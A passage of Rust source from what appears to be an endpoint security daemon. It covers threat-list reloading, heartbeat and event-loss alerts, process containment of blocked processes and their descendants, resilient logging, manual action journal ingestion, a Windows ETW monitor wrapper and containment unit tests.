            event = threat_events.recv(), if threat_events_open && !shutdown_requested => match event {
                Ok(ReloadEvent::Loaded(report)) => {
                    append_resilient(
                        sink.as_mut(),
                        &mut pending,
                        threat_list_loaded(&report),
                        &mut recovery,
                        &mut log_outage,
                    )
                    .await;
                    analyzer.set_threats(threat_watcher.current());
                }
                Ok(ReloadEvent::Rejected(rejected)) => {
                    tracing::warn!(error = %rejected.error, "threat list reload rejected");
                    append_resilient(
                        sink.as_mut(),
                        &mut pending,
                        LogRecord::ThreatListRejected {
                            timestamp: Utc::now(),
                            error: rejected.error,
                            files: threat_files(&rejected.files),
                        },
                        &mut recovery,
                        &mut log_outage,
                    )
                    .await;
                }
                Err(broadcast::error::RecvError::Lagged(skipped)) => {
                    tracing::warn!(skipped, "threat reload events lagged; resyncing");
                    analyzer.set_threats(threat_watcher.current());
                }
                Err(broadcast::error::RecvError::Closed) => threat_events_open = false,
            },
            changed = threat_updates.changed(), if threat_updates_open && !shutdown_requested => match changed {
                Ok(()) => analyzer.set_threats(threat_watcher.current()),
                Err(_) => threat_updates_open = false,
            },
            changed = suppression_updates.changed(), if suppression_updates_open && !shutdown_requested => match changed {
                Ok(()) => policy.set_suppressions(suppression_watcher.current()),
                Err(_) => suppression_updates_open = false,
            },
            event = suppression_events.recv(), if suppression_events_open && !shutdown_requested => match event {
                Ok(SuppressionReloadEvent::Loaded(report)) => tracing::info!(
                    loaded = report.loaded,
                    expired_pruned = report.expired_pruned,
                    "suppressions reloaded"
                ),
                Ok(SuppressionReloadEvent::Rejected(rejected)) => {
                    tracing::warn!(error = %rejected.error, "suppression reload rejected");
                }
                Err(broadcast::error::RecvError::Lagged(skipped)) => {
                    tracing::warn!(skipped, "suppression reload events lagged");
                }
                Err(broadcast::error::RecvError::Closed) => suppression_events_open = false,
            },
            _ = heartbeat_tick.tick(), if !shutdown_requested => {
                let now = Instant::now();
                while loss_window.front().is_some_and(|(at, _)| now.duration_since(*at) >= Duration::from_secs(60)) {
                    loss_window.pop_front();
                }
                let heartbeat_timed_out = source.expects_heartbeat()
                    && now.duration_since(*last_heartbeat.get_or_insert(now)) >= heartbeat_timeout;
                if heartbeat_timed_out && !heartbeat_outage {
                    heartbeat_outage = true;
                    let record = LogRecord::HookHeartbeatLost { timestamp: Utc::now() };
                    append_resilient(sink.as_mut(), &mut pending, record, &mut recovery, &mut log_outage).await;
                    broadcast_alert(&alerts, DaemonAlert::HeartbeatLost {
                        level: AlertLevel::High,
                    });
                }
            }
            event = source.next() => match event {
                Some(sourced) => {
                    let SourcedEvent { raw, timing } = sourced;
                    if let Some(recorder) = &mut recorder {
                        recorder.record(&raw);
                    }
                    match raw.event_kind {
                        EventKind::EventLoss { count } => {
                            let now = Instant::now();
                            loss_window.push_back((now, count));
                            let total = loss_window.iter().fold(0u64, |sum, (_, n)| sum.saturating_add(*n));
                            append_resilient(sink.as_mut(), &mut pending, LogRecord::EventLoss { timestamp: Utc::now(), count }, &mut recovery, &mut log_outage).await;
                            broadcast_alert(&alerts, DaemonAlert::EventLoss { count });
                            if total > drop_burst_per_min {
                                if !drop_alerted {
                                    drop_alerted = true;
                                    broadcast_alert(&alerts, DaemonAlert::DropBurst {
                                        count: total,
                                        level: AlertLevel::High,
                                    });
                                }
                            } else {
                                drop_alerted = false;
                            }
                        }
                        EventKind::HookHeartbeat => {
                            last_heartbeat = Some(Instant::now());
                            heartbeat_outage = false;
                        }
                        _ => {
                            let arrival_containment = if raw.event_kind == EventKind::ProcessSpawn {
                                process_children.observe(raw.pid, raw.ppid, raw.timestamp_ns);
                                let identity_now = Instant::now();
                                process_identities.observe(raw.pid, raw.timestamp_ns, identity_now);
                                let parent_start = process_identities.start_time(raw.ppid, identity_now);
                                contain_mode.and_then(|mode| contain_on_arrival(
                                    &mut contained_set,
                                    containment.as_ref(),
                                    mode,
                                    ProcessArrival { pid: raw.pid, ppid: raw.ppid, start_ns: raw.timestamp_ns, parent_start_ns: parent_start },
                                    Instant::now(),
                                ))
                            } else { None };
                            let raw_pid = raw.pid;
                            let raw_timestamp = raw.timestamp_ns;
                            let id = next_event_id;
                            next_event_id = next_event_id.saturating_add(1);
                            let analyzer_start = Instant::now();
                            let classified = Box::pin(analyzer.classify(id, raw)).await?;
                            let analyzer_done = Instant::now();
                            let info = policy.decide(&classified, None);
                            let decision_done = Instant::now();
                            let pipeline_ms = elapsed_ms(analyzer_start, decision_done);
                            latencies.pipeline.record(pipeline_ms);
                            let event_ms = |ns: u64| ns / 1_000_000;
                            if timing.event_time_ns != 0 && timing.callback_time_ns >= timing.event_time_ns {
                                latencies.etw_delivery.record(event_ms(timing.callback_time_ns - timing.event_time_ns));
                            }
                            let body = LogEntryBody {
                                timestamp: Utc::now(),
                                event: classified,
                                decision: info.decision,
                                extra_tags: {
                                    let mut tags: Vec<String> = info.extra_tags.iter_names().map(|(name, _)| name.to_owned()).collect();
                                    if debug_all {
                                        tags.push("debug_mode".to_owned());
                                    }
                                    tags
                                },
                                suppressed_by: info.suppressed_by,
                            };
                            if body.decision == Decision::Block && arrival_containment.is_none() && let Some(mode) = contain_mode {
                                action_starts.insert(id, analyzer_done, decision_done);
                                let targets = process_children.descendants(raw_pid);
                                let backend = Arc::clone(&containment);
                                let target = grabe_contain::Target { pid: raw_pid, expected_start_unix_ns: process_identities.start_time(raw_pid, Instant::now()).unwrap_or(raw_timestamp) };
                                let tx = containment_tx.clone();
                                let event_id = body.event.id;
                                let event_seconds = raw_timestamp / 1_000_000_000;
                                let event_nanos = (raw_timestamp % 1_000_000_000) as u32;
                                tokio::task::spawn_blocking(move || {
                                    for (target, reason) in std::iter::once((target, grabe_logger::ContainmentReason::Direct)).chain(targets.into_iter().map(|target| (target, grabe_logger::ContainmentReason::DescendantOfContained))) {
                                        let outcome = backend.contain(target, mode);
                                        let now = Utc::now();
                                        let event_time = chrono::DateTime::from_timestamp(event_seconds as i64, event_nanos).unwrap_or(now);
                                        let latency_ms = u64::try_from((now - event_time).num_milliseconds().max(0)).unwrap_or(u64::MAX);
                                        let contained = matches!(outcome, grabe_contain::Outcome::Contained { .. } | grabe_contain::Outcome::DryRun).then_some(target);
                                        let record = LogRecord::ContainmentAction { timestamp: now, event_id, pid: target.pid, mode, outcome, latency_ms, reason: Some(reason) };
                                        let _ = tx.send(ContainmentLog { record, contained });
                                    }
                                });
                            }
                            if let (Some(mode), Some((target, reason, outcome))) = (contain_mode, arrival_containment) {
                                let now = Utc::now();
                                let record = LogRecord::ContainmentAction {
                                    timestamp: now,
                                    event_id: body.event.id,
                                    pid: target.pid,
                                    mode,
                                    outcome: outcome.clone(),
                                    latency_ms: 0,
                                    reason: Some(reason),
                                };
                                let contained = matches!(outcome, grabe_contain::Outcome::Contained { .. } | grabe_contain::Outcome::DryRun).then_some(target);
                                if let Some(target) = contained {
                                    contained_set.insert(target.pid, target.expected_start_unix_ns, Instant::now());
                                }
                                append_resilient(sink.as_mut(), &mut pending, record, &mut recovery, &mut log_outage).await;
                            }
                            if matches!(body.decision, Decision::Alert(AlertLevel::High)) {
                                broadcast_alert(&alerts, DaemonAlert::Event(Box::new(body.clone())));
                            }
                            append_resilient(sink.as_mut(), &mut pending, LogRecord::Event(body), &mut recovery, &mut log_outage).await;
                        }
                    }
                }
                None => break,
            },
            _ = stats_tick.tick(), if !shutdown_requested => {
                latencies.log("60s");
                latencies = LatencySummary::default();
                if !containment_latencies.is_empty() {
                    let mut sorted = containment_latencies.clone();
                    sorted.sort_unstable();
                    let median = sorted[sorted.len() / 2];
                    let maximum = *sorted.last().unwrap_or(&0);
                    tracing::info!(contained = containment_counts[0], descendants_contained, dry_run = containment_counts[1], refused = containment_counts[2], identity_mismatch = containment_counts[3], already_exited = containment_counts[4], median_latency_ms = median, maximum_latency_ms = maximum, "containment summary");
                }
                tracing::info!(malformed = journal_skips.malformed, oversize = journal_skips.oversize, unknown_key = journal_skips.unknown_key, rate_capped = journal_skips.rate_capped, "manual action journal skip summary");
                if let Some(stats) = source.monitor_stats() {
                    tracing::info!(
                        events_seen = stats.events_seen,
                        event_ids = ?stats.event_ids,
                        events_ignored = stats.events_ignored,
                        cmdline_unavailable = stats.cmdline_unavailable,
                        cmdline_over_50ms = stats.cmdline_over_50ms,
                        cmdline_median_ms = stats.cmdline_median_ms,
                        cmdline_unavailable_percent = percentage(stats.cmdline_unavailable, stats.process_start_events),
                        path_unmapped = stats.path_unmapped,
                        roots_skipped = stats.roots_skipped,
                        roots_seeded = stats.roots_seeded,
                        roots_unresolved = stats.roots_unresolved,
                        events_lost_total = stats.events_lost,
                        recorded_events = recorder.as_ref().map_or(0, |r| r.events),
                        recording_errors = recorder.as_ref().map_or(0, |r| r.errors),
                        "monitor event summary"
                    );
                } else {
                    tracing::info!(
                        recorded_events = recorder.as_ref().map_or(0, |r| r.events),
                        recording_errors = recorder.as_ref().map_or(0, |r| r.errors),
                        "event summary"
                    );
                }
            },
            _ = recording_tick.tick(), if recorder.is_some() => {
                if let Some(recorder) = &mut recorder { recorder.flush(); }
            }
        }
    }

    drop(containment_tx);
    while let Some(item) = containment_rx.recv().await {
        let ContainmentLog { record, contained } = item;
        if let Some(target) = contained {
            contained_set.insert(target.pid, target.expected_start_unix_ns, Instant::now());
        }
        if let LogRecord::ContainmentAction {
            outcome,
            latency_ms,
            reason,
            ..
        } = &record
        {
            if *reason == Some(grabe_logger::ContainmentReason::DescendantOfContained)
                && matches!(outcome, grabe_contain::Outcome::Contained { .. })
            {
                descendants_contained = descendants_contained.saturating_add(1);
            }
            match outcome {
                grabe_contain::Outcome::Contained { .. } => containment_counts[0] += 1,
                grabe_contain::Outcome::DryRun => containment_counts[1] += 1,
                grabe_contain::Outcome::Refused(_) => containment_counts[2] += 1,
                grabe_contain::Outcome::IdentityMismatch => containment_counts[3] += 1,
                grabe_contain::Outcome::AlreadyExited => containment_counts[4] += 1,
                _ => {}
            }
            containment_latencies.push(*latency_ms);
        }
        append_resilient(
            sink.as_mut(),
            &mut pending,
            record,
            &mut recovery,
            &mut log_outage,
        )
        .await;
    }
    let mut sorted = containment_latencies;
    sorted.sort_unstable();
    let median = sorted.get(sorted.len() / 2).copied().unwrap_or(0);
    let maximum = sorted.last().copied().unwrap_or(0);
    tracing::info!(
        contained = containment_counts[0],
        descendants_contained,
        dry_run = containment_counts[1],
        refused = containment_counts[2],
        identity_mismatch = containment_counts[3],
        already_exited = containment_counts[4],
        median_latency_ms = median,
        maximum_latency_ms = maximum,
        "containment shutdown summary"
    );
    latencies.log("shutdown");
    tracing::info!(
        malformed = journal_skips.malformed,
        oversize = journal_skips.oversize,
        unknown_key = journal_skips.unknown_key,
        rate_capped = journal_skips.rate_capped,
        "manual action journal shutdown summary"
    );
    if let Some(stats) = source.monitor_stats() {
        tracing::info!(
            events_seen = stats.events_seen,
            event_ids = ?stats.event_ids,
            events_ignored = stats.events_ignored,
            cmdline_unavailable = stats.cmdline_unavailable,
            cmdline_over_50ms = stats.cmdline_over_50ms,
            cmdline_median_ms = stats.cmdline_median_ms,
            cmdline_unavailable_percent = percentage(stats.cmdline_unavailable, stats.process_start_events),
            path_unmapped = stats.path_unmapped,
            roots_skipped = stats.roots_skipped,
            roots_seeded = stats.roots_seeded,
            roots_unresolved = stats.roots_unresolved,
            events_lost_total = stats.events_lost,
            recorded_events = recorder.as_ref().map_or(0, |r| r.events),
            recording_errors = recorder.as_ref().map_or(0, |r| r.errors),
            "monitor shutdown summary"
        );
    } else {
        tracing::info!(
            recorded_events = recorder.as_ref().map_or(0, |r| r.events),
            recording_errors = recorder.as_ref().map_or(0, |r| r.errors),
            "shutdown summary"
        );
    }
    if let Some(recorder) = &mut recorder {
        recorder.flush();
    }
    if let (Some(meta), Some(path)) = (&mut recording_meta, recording_meta_path) {
        meta.end_time = Some(Utc::now().to_rfc3339());
        meta.event_count = recorder.as_ref().map_or(0, |recorder| recorder.events);
        write_meta_atomic(&path, meta).map_err(|source| DaemonError::Recording { path, source })?;
    }
    sink.flush()?;
    Ok(())
}

fn percentage(part: u64, total: u64) -> f64 {
    if total == 0 {
        0.0
    } else {
        (part as f64 / total as f64) * 100.0
    }
}

fn write_meta_atomic(path: &Path, meta: &RecordingMeta) -> io::Result<()> {
    let mut temp = path.as_os_str().to_owned();
    temp.push(format!(".{}.tmp", std::process::id()));
    let temp = PathBuf::from(temp);
    write_meta(&temp, meta)?;
    fs::rename(&temp, path)
}

async fn append_resilient(
    logger: &mut dyn LogSink,
    pending: &mut VecDeque<LogRecord>,
    record: LogRecord,
    runtime: &mut LogRecovery,
    outage: &mut bool,
) {
    if !pending.is_empty() {
        if retain_bounded(pending, record, runtime.ring_limit) {
            runtime.dropped = runtime.dropped.saturating_add(1);
        }
    } else if let Err(error) = logger.append(record.clone()) {
        if retain_bounded(pending, record, runtime.ring_limit) {
            runtime.dropped = runtime.dropped.saturating_add(1);
        }
        if !*outage {
            *outage = true;
            broadcast_alert(
                &runtime.alerts,
                DaemonAlert::LoggerFailure {
                    message: error.to_string(),
                },
            );
        }
    }
    if pending.is_empty() {
        return;
    }
    match logger.reopen() {
        Ok(()) => {
            while let Some(item) = pending.pop_front() {
                if let Err(error) = logger.append(item.clone()) {
                    if retain_front_bounded(pending, item, runtime.ring_limit) {
                        runtime.dropped = runtime.dropped.saturating_add(1);
                    }
                    if !*outage {
                        *outage = true;
                        broadcast_alert(
                            &runtime.alerts,
                            DaemonAlert::LoggerFailure {
                                message: error.to_string(),
                            },
                        );
                    }
                    break;
                }
            }
            if pending.is_empty() && runtime.dropped > 0 {
                let loss = LogRecord::EventLoss {
                    timestamp: Utc::now(),
                    count: runtime.dropped,
                };
                if logger.append(loss).is_ok() {
                    runtime.dropped = 0;
                }
            }
            if pending.is_empty() && runtime.dropped == 0 {
                *outage = false;
            }
        }
        Err(error) => {
            if !*outage {
                *outage = true;
                broadcast_alert(
                    &runtime.alerts,
                    DaemonAlert::LoggerFailure {
                        message: error.to_string(),
                    },
                );
            }
        }
    }
}

struct LogRecovery {
    ring_limit: usize,
    alerts: broadcast::Sender<DaemonAlert>,
    dropped: u64,
}

#[derive(serde::Deserialize)]
#[serde(deny_unknown_fields)]
struct ManualJournalLine {
    time: chrono::DateTime<Utc>,
    pid: u32,
    action: grabe_logger::ManualAction,
    outcome: grabe_contain::Outcome,
}

#[derive(Clone, Copy, Debug, Default)]
struct JournalSkipCounts {
    malformed: u64,
    oversize: u64,
    unknown_key: u64,
    rate_capped: u64,
}

impl JournalSkipCounts {
    fn add(&mut self, other: Self) {
        self.malformed = self.malformed.saturating_add(other.malformed);
        self.oversize = self.oversize.saturating_add(other.oversize);
        self.unknown_key = self.unknown_key.saturating_add(other.unknown_key);
        self.rate_capped = self.rate_capped.saturating_add(other.rate_capped);
    }
}

struct ManualJournalBatch {
    records: Vec<LogRecord>,
    skips: JournalSkipCounts,
}

fn ingest_manual_actions(path: &Path, offset_path: &Path) -> std::io::Result<ManualJournalBatch> {
    use std::io::{Read, Seek, SeekFrom};
    const MAX_LINE: usize = 4096;
    const MAX_PER_SECOND: usize = 100;
    let mut offset = fs::read_to_string(offset_path)
        .ok()
        .and_then(|s| s.parse::<u64>().ok())
        .unwrap_or(0);
    let mut file = match fs::File::open(path) {
        Ok(file) => file,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
            return Ok(ManualJournalBatch {
                records: Vec::new(),
                skips: JournalSkipCounts::default(),
            });
        }
        Err(e) => return Err(e),
    };
    if file.metadata()?.len() < offset {
        offset = 0;
    }
    file.seek(SeekFrom::Start(offset))?;
    let mut bytes = Vec::new();
    file.read_to_end(&mut bytes)?;
    let mut records = Vec::new();
    let mut skips = JournalSkipCounts::default();
    let mut consumed = 0usize;
    let mut lines = 0usize;
    for chunk in bytes.split_inclusive(|b| *b == b'\n') {
        if chunk.last() != Some(&b'\n') {
            break;
        }
        consumed += chunk.len();
        lines += 1;
        if lines > MAX_PER_SECOND {
            skips.rate_capped = skips.rate_capped.saturating_add(1);
            continue;
        }
        let line = &chunk[..chunk.len() - 1];
        if line.len() > MAX_LINE {
            skips.oversize = skips.oversize.saturating_add(1);
            continue;
        }
        match serde_json::from_slice::<ManualJournalLine>(line) {
            Ok(entry) => records.push(LogRecord::ManualActionReported {
                timestamp: entry.time,
                pid: entry.pid,
                action: entry.action,
                outcome: entry.outcome,
            }),
            Err(error) if error.to_string().contains("unknown field") => {
                skips.unknown_key = skips.unknown_key.saturating_add(1)
            }
            Err(_) => skips.malformed = skips.malformed.saturating_add(1),
        }
    }
    offset = offset.saturating_add(consumed as u64);
    fs::write(offset_path, offset.to_string())?;
    Ok(ManualJournalBatch { records, skips })
}

fn retain_bounded(pending: &mut VecDeque<LogRecord>, record: LogRecord, limit: usize) -> bool {
    let dropped = pending.len() == limit;
    if dropped {
        pending.pop_front();
    }
    pending.push_back(record);
    dropped
}

fn retain_front_bounded(
    pending: &mut VecDeque<LogRecord>,
    record: LogRecord,
    limit: usize,
) -> bool {
    let dropped = pending.len() == limit;
    if dropped {
        pending.pop_back();
    }
    pending.push_front(record);
    dropped
}

fn threat_list_loaded(report: &LoadReport) -> LogRecord {
    LogRecord::ThreatListLoaded {
        timestamp: Utc::now(),
        files: threat_files(&report.files),
    }
}

fn threat_files(files: &[FileDigest]) -> Vec<ThreatListFile> {
    files
        .iter()
        .map(|file| ThreatListFile {
            name: file.name.clone(),
            sha256: file.sha256.clone(),
            bytes: u64::try_from(file.bytes).unwrap_or(u64::MAX),
        })
        .collect()
}

fn previous_run_gap(file: &Path) -> u64 {
    let Ok(modified) = fs::metadata(file).and_then(|metadata| metadata.modified()) else {
        return 0;
    };
    SystemTime::now()
        .duration_since(modified)
        .map(|gap| gap.as_secs())
        .unwrap_or(0)
}

/// A stream of intercepted raw events.
///
/// The real interceptors will implement this trait later. Keeping the trait
/// (rather than a concrete ETW/eBPF type) lets the loop be driven by a recording
/// in tests.
pub trait EventSource {
    fn next(&mut self) -> impl Future<Output = Option<SourcedEvent>> + Send;

    #[cfg(windows)]
    fn startup(&mut self) -> Result<(), DaemonError> {
        Ok(())
    }

    #[cfg(windows)]
    fn process_attached(&mut self, _pid: u32, _bundle_dir: &Path) -> Result<(), DaemonError> {
        Ok(())
    }

    #[cfg(windows)]
    fn process_exited(&mut self, _pid: u32) {}

    /// Whether this source is expected to report `HookHeartbeat` events.
    fn expects_heartbeat(&self) -> bool {
        false
    }

    #[cfg(windows)]
    fn monitor_stats(&self) -> Option<grabe_interceptor_win::MonitorStats> {
        None
    }

    /// Stop the underlying event producer while allowing already queued events
    /// to be drained by subsequent calls to [`EventSource::next`].
    fn stop(&mut self) -> Result<(), DaemonError> {
        Ok(())
    }
}

#[cfg(windows)]
mod windows_monitor {
    use super::{DaemonError, EventSource, EventTiming, SourcedEvent};
    use grabe_interceptor_win::{EtwMonitor, MonitorConfig, MonitorError};
    use tokio::sync::mpsc;

    type MonitorControl<T> = Box<dyn FnMut(T) -> Result<(), MonitorError> + Send>;
    type BundleDirControl =
        Box<dyn for<'a> FnMut(&'a std::path::Path) -> Result<(), MonitorError> + Send>;

    pub struct MonitorHandle {
        receiver: mpsc::Receiver<grabe_interceptor_win::TimedEvent>,
        stop: Box<dyn FnMut() -> Result<(), MonitorError> + Send>,
        stats: Box<dyn Fn() -> grabe_interceptor_win::MonitorStats + Send>,
        add_root: MonitorControl<(u32, Option<std::path::PathBuf>)>,
        add_bundle_dir: BundleDirControl,
    }

    impl MonitorHandle {
        fn from_etw(monitor: EtwMonitor) -> Self {
            let (_sender, closed_receiver) = mpsc::channel(1);
            let monitor = std::sync::Arc::new(std::sync::Mutex::new(monitor));
            let receiver = std::mem::replace(&mut monitor.lock().unwrap().events, closed_receiver);
            let stats = {
                let monitor = monitor.lock().unwrap();
                monitor.stats_handle()
            };
            let stop_monitor = std::sync::Arc::clone(&monitor);
            let root_monitor = std::sync::Arc::clone(&monitor);
            let bundle_monitor = std::sync::Arc::clone(&monitor);
            Self {
                receiver,
                stop: Box::new(move || stop_monitor.lock().unwrap().stop()),
                stats: Box::new(move || stats.stats()),
                add_root: Box::new(move |(pid, hint)| {
                    root_monitor.lock().unwrap().add_root(pid, hint.as_deref())
                }),
                add_bundle_dir: Box::new(move |path| {
                    bundle_monitor.lock().unwrap().add_bundle_dir(path)
                }),
            }
        }

        pub fn from_receiver(
            receiver: mpsc::Receiver<grabe_interceptor_win::TimedEvent>,
            stop: impl FnMut() -> Result<(), MonitorError> + Send + 'static,
        ) -> Self {
            Self::from_receiver_with_control(receiver, stop, |_| Ok(()), |_| Ok(()))
        }

        pub(super) fn from_receiver_with_control(
            receiver: mpsc::Receiver<grabe_interceptor_win::TimedEvent>,
            stop: impl FnMut() -> Result<(), MonitorError> + Send + 'static,
            add_root: impl FnMut((u32, Option<std::path::PathBuf>)) -> Result<(), MonitorError>
            + Send
            + 'static,
            add_bundle_dir: impl FnMut(&std::path::Path) -> Result<(), MonitorError> + Send + 'static,
        ) -> Self {
            Self {
                receiver,
                stop: Box::new(stop),
                stats: Box::new(grabe_interceptor_win::MonitorStats::default),
                add_root: Box::new(add_root),
                add_bundle_dir: Box::new(add_bundle_dir),
            }
        }

        fn stop(&mut self) -> Result<(), MonitorError> {
            (self.stop)()
        }

        pub fn stats(&self) -> grabe_interceptor_win::MonitorStats {
            (self.stats)()
        }

        fn add_root(
            &mut self,
            pid: u32,
            hint: Option<std::path::PathBuf>,
        ) -> Result<(), MonitorError> {
            (self.add_root)((pid, hint))
        }
        fn add_bundle_dir(&mut self, path: &std::path::Path) -> Result<(), MonitorError> {
            (self.add_bundle_dir)(path)
        }
    }

    pub trait MonitorFactory: Send + Sync {
        fn start(&self, cfg: MonitorConfig) -> Result<MonitorHandle, MonitorError>;
    }

    #[derive(Default)]
    pub struct EtwMonitorFactory;

    impl MonitorFactory for EtwMonitorFactory {
        fn start(&self, cfg: MonitorConfig) -> Result<MonitorHandle, MonitorError> {
            EtwMonitor::start(cfg).map(MonitorHandle::from_etw)
        }
    }

    pub struct MonitorEventSource<F> {
        factory: F,
        monitor: Option<MonitorHandle>,
        debug_all: bool,
        bundle_dir: Option<std::path::PathBuf>,
    }

    impl<F: MonitorFactory> MonitorEventSource<F> {
        pub fn new(factory: F, debug_all: bool) -> Self {
            Self {
                factory,
                monitor: None,
                debug_all,
                bundle_dir: None,
            }
        }

        pub fn with_bundle_dir(mut self, path: Option<std::path::PathBuf>) -> Self {
            self.bundle_dir = path;
            self
        }

        fn start(&mut self) -> Result<(), DaemonError> {
            let cfg = MonitorConfig {
                root_pids: Vec::new(),
                debug_all: self.debug_all,
            };
            let pid = None;
            self.monitor = Some(
                self.factory
                    .start(cfg)
                    .map_err(|error| super::monitor_start_error(error, pid))?,
            );
            Ok(())
        }

        pub fn start_at_startup(&mut self) -> Result<(), DaemonError> {
            if self.monitor.is_none() {
                self.start()?;
                if let (Some(path), Some(monitor)) = (&self.bundle_dir, self.monitor.as_mut()) {
                    monitor
                        .add_bundle_dir(path)
                        .map_err(|e| super::monitor_start_error(e, None))?;
                }
            }
            Ok(())
        }
    }

    impl<F: MonitorFactory> EventSource for MonitorEventSource<F> {
        async fn next(&mut self) -> Option<SourcedEvent> {
            match self.monitor.as_mut() {
                Some(monitor) => monitor.receiver.recv().await.map(|event| SourcedEvent {
                    raw: event.event,
                    timing: EventTiming {
                        event_time_ns: event.timing.event_time_ns,
                        callback_time_ns: event.timing.callback_time_ns,
                        handoff_time_ns: event.timing.handoff_time_ns,
                    },
                }),
                None => std::future::pending().await,
            }
        }

        fn startup(&mut self) -> Result<(), DaemonError> {
            self.start_at_startup()
        }

        fn process_attached(
            &mut self,
            pid: u32,
            bundle_dir: &std::path::Path,
        ) -> Result<(), DaemonError> {
            let monitor = self.monitor.as_mut().ok_or_else(|| {
                super::monitor_start_error(MonitorError::EventReceiverClosed, None)
            })?;
            monitor
                .add_bundle_dir(bundle_dir)
                .map_err(|e| super::monitor_start_error(e, Some(pid)))?;
            monitor
                .add_root(pid, Some(std::path::PathBuf::from("ProcessAttached.exe")))
                .map_err(|e| super::monitor_start_error(e, Some(pid)))
        }

        fn process_exited(&mut self, _pid: u32) {}

        fn expects_heartbeat(&self) -> bool {
            self.monitor.is_some()
        }

        fn monitor_stats(&self) -> Option<grabe_interceptor_win::MonitorStats> {
            self.monitor.as_ref().map(MonitorHandle::stats)
        }

        fn stop(&mut self) -> Result<(), DaemonError> {
            if let Some(monitor) = self.monitor.as_mut() {
                monitor.stop()?;
            }
            Ok(())
        }
    }
}

#[cfg(windows)]
fn monitor_start_error(
    error: grabe_interceptor_win::MonitorError,
    pid: Option<u32>,
) -> DaemonError {
    use grabe_interceptor_win::MonitorError;
    let code = match &error {
        MonitorError::AdministratorRequired => Some(5),
        MonitorError::EtwStatus { status, .. } => Some(*status),
        _ => None,
    };
    if let Some(code) = code {
        let message = std::io::Error::from_raw_os_error(code as i32).to_string();
        let hint = if code == 5 {
            "; requires Administrator, run from an elevated terminal".to_owned()
        } else {
            "; check for an existing ETW session or provider configuration".to_owned()
        };
        DaemonError::MonitorStart {
            pid,
            time: chrono::Utc::now().to_rfc3339(),
            code,
            message,
            hint,
            source: error,
        }
    } else {
        DaemonError::Monitor(error)
    }
}

#[cfg(windows)]
pub use windows_monitor::{EtwMonitorFactory, MonitorEventSource, MonitorFactory, MonitorHandle};

#[cfg(test)]
mod containment_tests {
    use super::*;
    use std::sync::Mutex;

    #[derive(Default)]
    struct MockContainment(Mutex<Vec<grabe_contain::Target>>);

    impl Containment for MockContainment {
        fn contain(
            &self,
            target: grabe_contain::Target,
            _: grabe_contain::Mode,
        ) -> grabe_contain::Outcome {
            self.0.lock().unwrap().push(target);
            grabe_contain::Outcome::Contained { partial: false }
        }
    }

    fn target(pid: u32, start: u64) -> grabe_contain::Target {
        grabe_contain::Target {
            pid,
            expected_start_unix_ns: start,
        }
    }

    #[test]
    fn late_child_of_contained_process_is_contained() {
        let backend = MockContainment::default();
        let now = Instant::now();
        let mut set = ContainedSet::default();
        set.insert(10, 1_000, now);
        let action = contain_on_arrival(
            &mut set,
            &backend,
            grabe_contain::Mode::Suspend,
            ProcessArrival {
                pid: 11,
                ppid: 10,
                start_ns: 2_000,
                parent_start_ns: Some(1_000),
            },
            now,
        )
        .unwrap();
        assert_eq!(action.0, target(11, 2_000));
        assert_eq!(
            action.1,
            grabe_logger::ContainmentReason::DescendantOfContained
        );
        assert_eq!(
            action.2,
            grabe_contain::Outcome::Contained { partial: false }
        );
        assert_eq!(backend.0.lock().unwrap().as_slice(), &[target(11, 2_000)]);
        assert!(set.contains(11, 2_000, now));
    }

    #[test]
    fn child_of_unrelated_pid_is_not_contained() {
        let backend = MockContainment::default();
        let now = Instant::now();
        let mut set = ContainedSet::default();
        set.insert(10, 1_000, now);
        assert!(
            contain_on_arrival(
                &mut set,
                &backend,
                grabe_contain::Mode::Suspend,
                ProcessArrival {
                    pid: 11,
                    ppid: 20,
                    start_ns: 2_000,
                    parent_start_ns: Some(3_000)
                },
                now
            )
            .is_none()
        );
        assert!(backend.0.lock().unwrap().is_empty());
    }

    #[test]
    fn contained_set_expires_entries_after_ttl() {
        let now = Instant::now();
        let mut set = ContainedSet::default();
        set.insert(10, 1_000, now);
        assert!(set.contains(10, 1_000, now + CONTAINED_TTL - Duration::from_nanos(1)));
        assert!(!set.contains(10, 1_000, now + CONTAINED_TTL));
    }

    #[test]
    fn contained_set_does_not_match_reused_pid() {
        let backend = MockContainment::default();
        let now = Instant::now();
        let mut set = ContainedSet::default();
        set.insert(10, 1_000, now);
        assert!(!set.contains(10, 9_000, now));
        assert!(
            contain_on_arrival(
                &mut set,
                &backend,
                grabe_contain::Mode::Suspend,
                ProcessArrival {
                    pid: 11,
                    ppid: 10,
                    start_ns: 2_000,
                    parent_start_ns: Some(9_000)
                },
                now
            )
            .is_none()
        );
    }

    #[test]
    fn contained_set_is_bounded() {
        let now = Instant::now();
        let mut set = ContainedSet::default();
        for pid in 1..=(CONTAINED_CAP as u32 + 25) {
            set.insert(pid, u64::from(pid), now);
        }
        assert_eq!(set.rows.len(), CONTAINED_CAP);
        assert!(!set.contains(1, 1, now));
        assert!(set.contains(
            CONTAINED_CAP as u32 + 25,
            u64::from(CONTAINED_CAP as u32 + 25),
            now
        ));
    }

    #[test]
    fn descendant_tracking_is_bounded_and_finds_observed_children() {
        let mut map = BoundedDescendants::default();
        map.observe(1, 0, 1_000_000_000);
        map.observe(2, 1, 1_100_000_000);
        map.observe(3, 2, 1_200_000_000);
        let descendants = map.descendants(1);
        assert_eq!(descendants.len(), 2);
        assert!(descendants.iter().any(|target| target.pid == 3));
        for pid in 10..(10 + DESCENDANT_CAP as u32 + 20) {
            map.observe(pid, 1, 1_300_000_000);
        }
        assert!(map.rows.len() <= DESCENDANT_CAP);
    }

    #[test]
    fn containment_off_does_not_enable_block_policy() {
        assert!(!PolicyOptions::default().block_mode);
    }
}

#[cfg(all(windows, test))]
mod windows_monitor_tests {
    use super::*;
    use grabe_interceptor_win::{MonitorConfig, MonitorError};
    use std::sync::{Arc, Mutex};
    use tokio::sync::mpsc;

    #[derive(Clone, Default)]
    struct MockFactory {
        configs: Arc<Mutex<Vec<(Vec<u32>, bool)>>>,
        stops: Arc<Mutex<usize>>,
        controls: Arc<Mutex<Vec<String>>>,
        fail: Option<MonitorError>,
    }

    impl MonitorFactory for MockFactory {
        fn start(&self, cfg: MonitorConfig) -> Result<MonitorHandle, MonitorError> {
            if let Some(error) = &self.fail {
                return Err(error.clone());
            }
            self.configs
                .lock()
                .unwrap()
                .push((cfg.root_pids, cfg.debug_all));
            let (_tx, rx) = mpsc::channel(1);
            let stops = Arc::clone(&self.stops);
            let controls = Arc::clone(&self.controls);
